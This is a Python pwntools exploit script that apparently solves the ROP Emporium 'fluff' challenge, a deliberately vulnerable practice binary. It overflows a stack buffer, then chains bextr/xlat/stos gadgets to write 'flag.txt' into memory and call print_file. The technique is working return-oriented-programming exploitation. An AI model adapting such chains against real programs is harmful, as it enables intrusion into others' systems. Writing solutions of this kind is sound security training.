from pwn import *

binary = './fluff'
elf= context.binary= ELF(binary)
context.log_level= "debug"
context.terminal = ['tmux', 'splitw', '-h']

###gadgets

"""
0000000000400628 <questionableGadgets>:
  400628:	d7                   	xlat   BYTE PTR [rbx]
  400629:	c3                   	ret
  
  40062a:	5a                   	pop    rdx
  40062b:	59                   	pop    rcx
  40062c:	48 81 c1 f2 3e 00 00 	add    rcx,0x3ef2
  400633:	c4 e2 e8 f7 d9       	bextr  rbx,rcx,rdx
  400638:	c3                   	ret
  
  400639:	aa                   	stos   BYTE PTR [rdi],al
  40063a:	c3                   	ret
  40063b:	0f 1f 44 00 00       	nop    DWORD PTR [rax+rax*1+0x0]

"""  
POP_RDI= 0x4006a3  # pop rdi ; ret
RET = 0x400295 # ret
STOS = 0x400639 # stos   BYTE PTR [rdi],al ; ret  <=> mem[RDI] = AL ; RDI++
XLAT = 0x400628 # AL = mem[RBX +AL] (al=0) (al=char)
BEXTR = 0x40062a    #pop rdx ; pop rcx ; add rcx,0x3ef2 ; bextr rbx,rcx,rdx ; ret
                                        #→ RBX = address of a byte 
                                        # in memory that equals your 
                                        # desired character
                                        #(push rdx=0x0040, rcx=addr-0x3ef2)
ZERO = 0x400610  #mov eax, 0 ; pop rbp ; ret  (al=0)
OFFSET = 40

flag= b"flag.txt"
bss = elf.bss() + 0x100

def setup(flag):
    flagadd = []
    for c in flag:
      try:
        addr = next(elf.search(bytes([c])))
        flagadd.append(addr)
        print(f"{chr(c)} -> {hex(addr)}")
      except StopIteration:
        print(f"{chr(c)} not found")
    return flagadd    



def write_byte(flagadd):
     payload = b""
     for i in range(len(flagadd)):

        if i==0:
          subal= 0xb
        else : 
          subal= flag[i-1]  
          
        addr = flagadd[i] - 0x3ef2 - subal  #  goal=> RBX = adress("f")  in the other hand adress("f") = rbx+al and rbx= rcx and rcx = input value + 0x3ef2
        pay= flat(
            BEXTR,
            0x4000,  # start = 0x00 , len = 64 = 0x40  little endian
            addr,
            XLAT, # setting the char in al
            STOS
        )
        payload += pay
     return payload    


flagadd = setup(flag)

payload = flat( b"A"*OFFSET, POP_RDI , bss )
payload += write_byte(flagadd)
payload += p64(RET)
payload += p64(POP_RDI)
payload += p64(bss)
payload += p64(elf.plt['print_file'])

#for debugging the payload

p = gdb.debug('./fluff', '''
               b pwnme
               c
               ''')   

#p= process()
#p.recvuntil(b"> ")                          
p.sendline(payload)
p.interactive()